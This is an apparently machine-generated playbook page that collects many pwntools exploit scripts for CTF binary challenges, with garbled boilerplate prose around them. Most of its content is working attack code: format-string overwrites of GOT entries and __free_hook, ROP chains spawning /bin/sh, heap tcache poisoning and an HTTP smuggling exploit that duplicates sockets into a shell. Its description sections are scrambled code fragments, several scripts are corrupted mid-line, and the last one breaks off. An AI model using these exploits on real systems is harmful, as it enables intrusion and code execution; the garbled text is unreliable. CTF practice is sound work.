# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-85E3601200F00455`
> Repository: nobodyisnobody/write-ups
> Original path: 404CTF.2023/pwn/Cache-cache/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/404CTF.2023/pwn/Cache-cache/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** 404 CTF.2023
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2 libc = ELF('./libc.so.6') rop = ROP(exe)

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2 libc = ELF('./libc.so.6') rop = ROP(exe)

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python
- Docker

## Tools

python, pwntools, docker, strace

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *
import os
import ctypes
import base64
LIBC = ctypes.cdll.LoadLibrary('/lib/x86_64-linux-gnu/libc.so.6')

context.update(arch="amd64", os="linux")

exe = ELF("cache_cache_le_retour")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "challenges.404ctf.fr", "31725"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

p.recvuntil('toc\n', drop=True)
val = LIBC.time(0)

print('val = '+str(val))
q = process('./t1 '+str(val), shell=True)
passwd = <REDACTED_SECRET>'\n',drop=True)
print(b'pass = '+passwd)
q.close()

sla('passe ?', passwd)

# name of flag

fname = 'salle_au_tresor'
os.system('mkdir arc;rm mystere.zip;cd arc;ln -fs '+fname+' surprise.txt;zip --symlinks ../mystere.zip surprise.txt;cd ..;rm -fr arc')

f = open('mystere.zip', 'rb')
buff = f.read()
f.close()

p.recvuntil('couloir.\n', drop=True)

p.sendline(base64.b64encode(buff))

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2 overwrite return address

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'debug'

exe = ELF("vm")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

host, port = "challenges.404ctf.fr", "30813"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path,'pwn_my_vm.vmr'])

# overwrite return address
payload = b'A'*0x45+b'\x0e'

sla('name?\n', payload)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'debug'

exe = ELF("PLFS_patched")
libc = ELF("./libc.so.6")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "challenges.404ctf.fr", "32112"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

def liste(name):
  sla('> ', 'ListerLesFichiers '+name)

def recup(name):
  sla('> ', 'RécupérerLeFichier '+name)

def send(name):
  sla('> ', 'EnvoyerLeFichier '+name)

def free(name):
  sla('> ', 'SupprimerLeFichier '+name)

send('.%35$p.')
liste('.%35$p.')
libc.address = int(rcu('.0x','.'),16) - 0x24083
logbase()
free('.%35$p.')

target = libc.sym['system']
print('target = '+hex(target))
low1 = (target & 0xffff)
payload = '%'+str(low1)+'c%20$nAA'+p64(libc.sym['__free_hook'])
send(payload)
liste(payload)

low1 = ((target>>16) & 0xffff)
payload = "%"+str(low1)+'c%20$nAA'+p64(libc.sym['__free_hook']+2)
send(payload)
liste(payload)

low1 = ((target>>32) & 0xffff)
payload = "%"+str(low1)+'c%21$n;cat f*  ;'+p64(libc.sym['__free_hook']+4)
send(payload)
liste(payload)

free(payload)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2 libc = ELF('./libc.so.6') rop = ROP(exe)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

exe = ELF('./une_citation_pas_comme_les_autres_1_2')
#libc = ELF('./libc.so.6')
#rop = ROP(exe)

host, port = "challenges.404ctf.fr", "31719"

if args.REMOTE:
  p = remote(host,port)
else:
    p = process(exe.path)

sla('>>> ', '2')
sla(': ', '@%p.')
stack = int(rcu('@','.'),16)
logleak('stack', stack)

rop = ROP(exe)
leave_ret = rop.find_gadget(['leave', 'ret'])[0]
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
pop_rax = rop.find_gadget(['pop rax', 'ret'])[0]
pop_rsi = rop.find_gadget(['pop rsi', 'ret'])[0]
pop_rbp_leave = 0x000000000047cb3b # pop rbp ; clc ; leave ; ret
pop_rdx = 0x000000000047ce8b # pop rdx ; pop rbx ; ret
syscall = 0x000000000041a206 # syscall; ret;
xchg_edi_eax = 0x000000000046f686 # xchg edi, eax ; ret
# pivot here
fmt = fmtstr_payload(6, {(stack+0x5b8): pop_rbp_leave}, write_size='short')
sla('>>> ', '2')
sla(': ', fmt)

fmt = fmtstr_payload(6, {(stack+0x5c0): (stack+0x1b0+0x78)}, write_size='short')
sla('>>> ', '2')
sla(': ', fmt)

fmt = fmtstr_payload(6, {(stack+0x5a8): pop_rdi}, write_size='short')
fmt = fmt.ljust(0x60,b'\x00')+b'/app/citations.txt\x00'
fmt = fmt.ljust(0x80,b'\x00')
# open citations.txt
fmt += p64(pop_rdi)+p64(stack+0x1b0+0x60)+p64(pop_rsi)+p64(0)+p64(pop_rax)+p64(2)+p64(syscall)
# seek to the end
fmt += p64(xchg_edi_eax)+p64(pop_rsi)+p64((1>> ', '2')
sla(': ', fmt)
buff = p.recv()

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("une_citation_pas_comme_les_autres_2_2_patched")
libc = ELF("./libc-2.27.so")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "challenges.404ctf.fr", "30242"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

sla('>>> ' , '1')
sla('>>> ' , '1')
sla('[Vous] : ', "M'accuser, - justes dieux ! - De n'aimer plus... quand... j'aime plus !");
sla('[Vous] : ', "L'amour grandit berce dans mon ame inquiete... Que ce... cruel marmot prit pour... barcelonnette !")
sla('[Vous] : ', "Aussi l'ai-je tente, mais... tentative nulle. Ce... nouveau-ne, Madame, est un petit... Hercule.")
sla('[Vous] : ', "De sorte qu'il... strangula comme rien... Les deux serpents... Orgueil et... Doute.")

sla('[Vous] : ', '.%64$p..%65$p..%79$p.')
stack = int(rcu('.','.'),16)
logleak('stack', stack)
exe.address = int(rcu('.','.'),16) - 0x1132
logleak('prog base', exe.address)
libc.address = int(rcu('.','.'),16) - 0x21c87
logbase()
onegadgets = one_gadget(libc.path, libc.address)

fmt = fmtstr_payload(32, {exe.got['exit']: exe.address+0x970}, write_size='short')
sla('prie.\n', fmt)

sla('[Vous] : ', "\nM'accuser, - justes dieux ! - De n'aimer plus... quand... j'aime plus !");
sla('[Vous] : ', "L'amour grandit berce dans mon ame inquiete... Que ce... cruel marmot prit pour... barcelonnette !")
sla('[Vous] : ', "Aussi l'ai-je tente, mais... tentative nulle. Ce... nouveau-ne, Madame, est un petit... Hercule.")
sla('[Vous] : ', "De sorte qu'il... strangula comme rien... Les deux serpents... Orgueil et... Doute.")

fmt = fmtstr_payload(32, {exe.got['printf']: libc.sym['system']}, write_size='short')
sla('[Vous] : ', fmt)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("chall_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

host, port = "just-pwnme.bsides.shellmates.club", "443"

if args.REMOTE:
  p = remote(host,port,ssl=True)	# server requires ssl
else:
  p = process([exe.path])

# helpers
def alloc(idx,size,data=''):
  sla('choice : ', '0')
  sla('Index : ', str(idx))
  sla('Size : ', str(size))
  if (size):
    sa('Data : ', data)

def free(idx):
  sla('choice : ', '1')
  sla('Index : ', str(idx))

def show(idx):
  sla('choice : ', '2')
  sla('Index : ', str(idx))

def edit(idx,data):
  sla('choice : ', '3')
  sla('Index : ', str(idx))
  sla('Data : ', data)

# first free a heap chunk to leak heap base
alloc(0,0x100,'a')
alloc(1,0x100,'b')
free(0)
show(0)
heap = u64(p.recvuntil('\n',drop=True).ljust(8,b'\x00'))>12)) + p64(1))
  free(1)

# make chunk goes in unsorted, and leak libc base
free(0)
show(0)
libc.address = u64(p.recvuntil('\n',drop=True).ljust(8,b'\x00'))-0x219ce0
logbase()
rop = ROP(libc)

# get allocation on libc environ and leak stack environments vars address
alloc(0,0x100,p64((libc.sym['environ']-0x10) ^ (heap>>12)))
alloc(0,0x100,'a')
alloc(0,0x100,'a'*0x10)
show(0)
stack = u64(rcu(b'a'*0x10, b'\n').ljust(8,b'\x00'))
logleak('stack', stack)

# prepare ROP payload that will be written on stack
rop.raw(rop.find_gadget(['ret'])[0])	# one ret for stack alignement
rop.call(libc.symbols[b'system'],[next(libc.search(b'/bin/sh'))])
payload = p64(0)+rop.chain()

# get allocation on stack, and write ROP directly on main() return address
for i in range(2):
  edit(1,p64((heap+0x3b0)^ (heap>>12)) + p64(1))
  free(1)
alloc(0,0x100,p64((stack-0x128) ^ (heap>>12)))
alloc(0,0x100,'a')
alloc(0,0x100, payload)

# exit, and so execute our ROP
sla('choice : ', '4')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("unaligned_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

host, port = "unaligned.bsides.shellmates.club", "443"

if args.REMOTE:
  p = remote(host,port,ssl=True)
else:
  p = process([exe.path])

libc.address = int(rcu(': ', '\n'),16) - libc.sym['system']
logbase()

rop = ROP(libc)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
ret = rop.find_gadget(['ret'])[0]

payload = b'B'*0x28+p64(pop_rdi)+p64(next(libc.search(b'/bin/sh')))+p64(libc.address+0x4ee92)
sa('Name: ', payload)
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

exe = ELF('./chall')
libc = ELF('./libc.so.6')

if args.DOCKER:
  host, port = "127.0.0.1", "10105"
else:
  host, port = "babypwn2023.balsnctf.com", "10105"

if args.REMOTE:
  p = remote(host,port)
  if args.DOCKER:
    pause()
else:
    p = process(exe.path)

buff = 0x404c00
pop_rbp = 0x000000000040115d # pop rbp ; ret
ret = 0x000000000040101a
leave_ret = 0x00000000004011c5

# first payload , pivot on .bss
payload = b'A'*0x20+p64(buff)+p64(0x4011a0)
p.sendline(payload)
# second payload leak stdout by leaving gets/puts stack frame on .bss
payload2 = b'A'*0x20
payload2 += p64(buff+0x18)+p64(0x40101a)+p64(exe.sym['puts'])+p64(pop_rbp)+p64(0x404b20)+p64(ret)*10+p64(0x4011a0)
sla('Baby PWN 2023 :)\n', payload2)

# pivot on bss before stack frame and overwrite stdout address lsb byte with 0
sla('Baby PWN 2023 :)\n', b'A'*0x20+p64(0x404b80)+p64(0x4011a0)+p64(ret)*4+p64(pop_rbp) )
# pivot after stdout leak on .bss, then pivot on pop rbp in .bss
sla('Baby PWN 2023 :)\n', p64(0x4011a0)+p64(0xdeadbeef)*3+p64(0x404b48)+p64(leave_ret))

# now we will pivot before stdout, and will overwrite stdout beginning to have a leak & will pivot on last payload
payload3 = b'\x00'*0x20
payload3 += p64(0x404d08)+p64(0x4011a0)
payload3 = payload3.ljust(0xa0,b'\x00')
payload3 += p64(0xfbad1800)+p64(0)*3+p64(0x404010)+p64(0x404018)*3+p64(0x404019)	# stdout will leak address at 0x404010 which is stdout.. 
p.sendline(payload3)

# get our leak & calculate libc
libc.address = u64(rcu(')\n','\x42').ljust(8,b'\x00')) - libc.sym['_IO_2_1_stdout_']
logbase()

# last payload, simple system('/bin/sh')
rop = ROP(libc)
rop.call(libc.symbols['system'],[next(libc.search(b'/bin/sh'))])
p.sendline( b'B'*0x28 + rop.chain())
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *
import random

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("main_patched")
libc = ELF("./libc-2.31.so")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

host, port = "http2.france-cybersecurity-challenge.fr", "2106"

if not args.REMOTE:
  LPORT = random.randint(10000, 50000)
  print('LPORT='+str(LPORT))

p = remote(host,port)

REQ = 'GET //proc/self/maps HTTP/1.1\x0d\x0a'
REQ += 'connection: keep-alive\x0d\x0a'
REQ += 'content-length: 0\x0d\x0a\x0d\x0a'

# initialize leaks
prog = 0
lib = 0
heap = 0
# dump /proc/self/maps to leaks needed mappings
p.send(REQ)
while True:
  buff = p.recvline()
  if (b'r--p' in buff) and (prog==0):
    prog = int(buff.split(b'-')[0],16)
  if (b'heap' in buff) and (heap==0):
    heap = int(buff.split(b'-')[0],16)
    heap2 = int(p.recvline().split(b'-')[0],16)		# second heap for thread
  if (b'libc-2.31' in buff) and (lib==0):
    lib = int(buff.split(b'-')[0],16)
    break

libc.address = lib
exe.address = prog

logbase()
logleak('prog base', exe.address)
logleak('heap', heap)
logleak('heap2', heap2)

p.clean()

size = -1
REQ = 'POST /coincoin HTTP/1.1\x0d\x0a'
REQ += 'connection: keep-alive\x0d\x0a'
REQ += 'content-length: '+str(size)+'\x0d\x0a'
REQ += 'transfer-encoding:'+'1'+'\x0d\x0a'
REQ += '\x0d\x0a'

p.send(REQ)

REQ = 'POST /coincoin HTTP/1.1\x0d\x0a'
REQ += '\x0d\x0a'

p.send(REQ)

rop = ROP(libc)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
pop_rsi = rop.find_gadget(['pop rsi', 'ret'])[0]
pop_rdx = rop.find_gadget(['pop rdx', 'ret'])[0]
ret = rop.find_gadget(['ret'])[0]
# our ROP 
fd = 4
payload2 =  p64(pop_rdi)+p64(fd)+p64(pop_rsi)+p64(0)+p64(libc.sym['dup2'])  # dup2(4,0)
payload2 += p64(pop_rdi)+p64(fd)+p64(pop_rsi)+p64(1)+p64(libc.sym['dup2'])  # dup2(4,1)
payload2 += p64(pop_rdi)+p64(fd)+p64(pop_rsi)+p64(2)+p64(libc.sym['dup2'])
payload2 += p64(pop_rdi)+p64(next(libc.search(b'/bin/sh')))+p64(pop_rsi)+p64(0)+p64(pop_rdx)+p64(0)+p64(libc.sym[b'execve'])

# first payload set correct fp address, off, size, and p_body to jump over canary
payload1 =  p64(heap)+p64(heap2+0xb60)
payload1 += p64(0x38)+p64(0x38+0x30+len(payload2))
payload1 += p64(0)+p64(libc.address-(0x5220+0x60))
print('payload1:\n'+hexdump(payload1))
p.send(payload1)

# wait a bit to separate payload & then send our rop
sleep(2)
p.send(payload2)

sleep(1)
p.sendline('id;/app/getflag')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2 calculate prog base

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="i386", os="linux")
context.log_level = 'info'

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

exe = ELF('./zforth_patched')
libc = ELF('./libc.so.6')

host, port = "challenges.france-cybersecurity-challenge.fr", "2107"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path+' ./core.zf', shell=True)

# calculate prog base
sla('used\n', '-304 4 tell')
exe.address = u32(p.recvuntil('\n', drop=True))-0x6070
logleak('prog base', exe.address)

# calculate libc base
sl(str(exe.got['printf']-exe.sym['dict'])+' 4 tell')
libc.address = u32(p.recvuntil('\n', drop=True)) - libc.sym['printf']
logbase()

# put system() in fwrite GOT entry
val = libc.sym['system']
sl(str(val)+' '+str(exe.got['fwrite']-exe.sym['dict'])+' 4 !!')
# put 'sh' string in perror GOT entry
val = u32(b'sh\x00\x00')
sl(str(val)+' '+str(exe.got['perror']-exe.sym['dict'])+' 4 !!')

# call system('sh')
sl(str(exe.got['perror']-exe.sym['dict'])+' 4 tell')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="i386", os="linux")
context.log_level = 'info'

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

exe = ELF('./zforth_patched')
libc = ELF('./libc.so.6')

host, port = "challenges.france-cybersecurity-challenge.fr", "2105"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path+' ./core.zf', shell=True)

sla('used\n', '-300 4 tell')
exe.address = u32(p.recvuntil('\n', drop=True))-0x6074
logleak('prog base', exe.address)

sl(str(exe.got['printf']-exe.sym['dict'])+' 4 tell')
libc.address = u32(p.recvuntil('\n', drop=True)) - libc.sym['printf']
logbase()

sl(str(-((exe.address+0x61a0)+(0x100000000-(libc.address+0x1e7348))) )+' 80 tell')
buff = p.recv(80)
environ = u32(buff[0x48:0x4c])
logleak('stack environ', environ)

sl(str(-((exe.address+0x61a0)+(0x100000000-environ)) )+' 10000 tell')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'debug'

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

exe = ELF('./pterodactyle')

host, port = "challenges.france-cybersecurity-challenge.fr", "2102"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

USER = b'\x16\x13\x1a\x1e\x19'
PASS = b'\x3a\x0e\x24\x12\x34\x05\x44\x23\x27\x43\x53\x53\x20\x47\x05\x13'

def ROR(x, n, bits = 64):
    mask = (2**n) - 1
    mask_bits = x & mask
    return (x >> n) | (mask_bits > ', '1')
USER = decrypt(USER)
sa('>> ', USER)
PASS = decrypt(PASS)
print(hexdump(PASS))

sa('>> ', PASS)

sa('>> ', '2')
p.recvuntil(')\n', drop=True)

buff = p.recv(0x40)
print(hexdump(buff))

stack = u64(buff[0x10:0x18])
logleak('stack', stack)

val1 = u64(buff[0x08:0x10])
val2 = u64(buff[0x30:0x38])
val3 = u64(buff[0x38:0x40])
logleak('val1', val1)
logleak('val2', val2)
logleak('val3', val3)

val1 = ROR(val1,0x11)
val2 = ROR(val2,0x11)
val3 = ROR(val3,0x11)
logleak('val1', val1)
logleak('val2', val2)
logleak('val3', val3)

random = (stack-0x118) ^ val1
random = random & 0xfffffffffffff000
random |= (val3 & 0xfff) ^ 0x31f
logleak('random', random)

val1 = val1 ^ random
val2 = val2 ^ random
val3 = val3 ^ random
logleak('val1', val1)
logleak('val2', val2)
logleak('val3', val3)
exe.address = val3 - 0x131f
logleak('prog base', exe.address)

sa('>> ', '3')
payload = b'\x16\x13\x1a\x1e\x19'+b'\x00\x00'+b'A'*0x18
payload += b'A'*9 + p64( ROL((stack ^ random),0x11))
payload += b'A'*0x20 + p64(( ROL((stack ^ random),0x11))) + p64( ROL(((exe.address+0x1595) ^random),0x11))
sla('>> ', '1')
USER = decrypt(payload)
sa('>> ', USER)

PASS = b'\x3a\x0e\x24\x12\x34\x05\x44\x23\x27\x43\x53\x53\x20\x47\x05\x13'
PASS = decrypt(PASS)
sa('>> ', PASS)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

exe = ELF('./robot')

host, port = "challenges.france-cybersecurity-challenge.fr", "2101"

p = remote(host,port)

sla('Quitter\n', '1')
sla('> ', 'a')
sla('Quitter\n', '3')
sla('Quitter\n', '4')
sla('> ', 'a')
sla('Quitter\n', '5')

buff = p.recv()
buff = b''
for i in range(32):
  buff += p.recv(1)
print(hexdump(buff))
leak = u64(buff[16:24])

logleak('leak' , leak)
exe.address = leak - exe.sym['bleep']

sla('Quitter\n', '1')
sla('> ', 'a')
sla('Quitter\n', '3')

sla('Quitter\n', '4')
sla('> ', b'A'*16+p64(exe.address+0x147c))

sla('Quitter\n', '2')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'debug'

exe = ELF("chal_patched")
libc = ELF("./libc.so.6")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

host, port = "127.0.0.1", "1337"

if args.REMOTE:
  host, port = "wfw1.2023.ctfcompetition.com", "1337"

p = remote(host,port)

# read exe base
while (True):
  line = p.recvline()
  if (b'chal' in line) and (b'r--p' in line):
   exe.address = int(line[0:12],16)
   logleak('prog base', exe.address)
   break
  if b'syscall' in line:
    break

p.recvuntil('\n\n', drop=True)

# copy flag over the "Give me an address.." string
payload = hex(exe.address+0x21e9)+' 64'
p.send(payload.ljust(64,'\x00'))

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'debug'

exe = ELF("chal_patched")
libc = ELF("./libc.so.6")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

host, port = "127.0.0.1", "1337"

if args.REMOTE:
  host, port = "wfw2.2023.ctfcompetition.com", "1337"

p = remote(host,port)

# read exe base
while (True):
  line = p.recvline()
  if (b'chal' in line) and (b'r--p' in line):
   exe.address = int(line[0:12],16)
   logleak('prog base', exe.address)
   break
  if b'syscall' in line:
    break

p.recvuntil('\n\n', drop=True)

# we will use this hidden function to output the flag
'''
.text:000000000000143B BF 00 00 00 00                                   mov     edi, 0          ; status
.text:0000000000001440 E8 8B FC FF FF                                   call    _exit
.text:0000000000001445 8B 45 F4                                         mov     eax, [rbp+var_C]
.text:0000000000001448 48 8D 15 86 0C 00 00                             lea     rdx, large cs:20D5h ; "Somehow you got here??\n"
.text:000000000000144F 48 89 D6                                         mov     rsi, rdx        ; fmt
.text:0000000000001452 89 C7                                            mov     edi, eax        ; fd
.text:0000000000001454 B8 00 00 00 00                                   mov     eax, 0
.text:0000000000001459 E8 32 FC FF FF                                   call    _dprintf
.text:000000000000145E E8 CD FB FF FF                                   call    _abort
'''
# first copy flag over the "Somehow you got here??\n" string
payload = hex(exe.address+0x20d5)+' 64'
p.send(payload.ljust(64,'\x00'))
# then we erase (replace with pops)  the call _exit
payload = hex(exe.address+0x1443)+' 2'
p.send(payload.ljust(64,'\x00'))
payload = hex(exe.address+0x1442)+' 2'
